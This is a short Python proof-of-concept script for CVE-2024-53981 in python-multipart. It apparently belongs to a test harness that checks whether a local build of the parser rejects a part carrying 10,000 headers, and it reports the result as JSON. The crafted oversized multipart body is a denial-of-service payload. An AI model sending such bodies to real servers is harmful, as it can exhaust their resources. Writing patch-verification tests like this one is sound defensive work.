"""PoC for CVE-2024-53981 — python-multipart unlimited header count per part."""
import json
import sys
import time

sys.path.insert(0, "/workspace")
from python_multipart.multipart import MultipartParser, MultipartParseError

BOUNDARY = b"testboundary"

# 10,000 headers per part.
# A vulnerable parser processes all of them without raising any error.
# A correctly patched parser must reject this before completion.
N_HEADERS = 10_000
header_block = b"".join(b"X-H%d: value\r\n" % i for i in range(N_HEADERS))
body = b"--testboundary\r\n" + header_block + b"\r\ndata\r\n--testboundary--\r\n"

t0 = time.perf_counter()
outcome = "vulnerable"
error_msg = ""

try:
    parser = MultipartParser(BOUNDARY)
    parser.write(body)
    # Parsed 10,000 headers with no error — limit not enforced.
    outcome = "vulnerable"
except MultipartParseError as e:
    # Parser raised an error before finishing — header limit enforced.
    error_msg = str(e)
    outcome = "blocked"
except Exception as e:
    error_msg = str(e)
    outcome = "error"

elapsed = time.perf_counter() - t0

print(
    json.dumps(
        {
            "schema_version": "1.0",
            "harness_ok": True,
            "outcome": outcome,
            "elapsed_ms": round(elapsed * 1000, 2),
            "n_headers_sent": N_HEADERS,
            "error": error_msg,
        }
    )
)
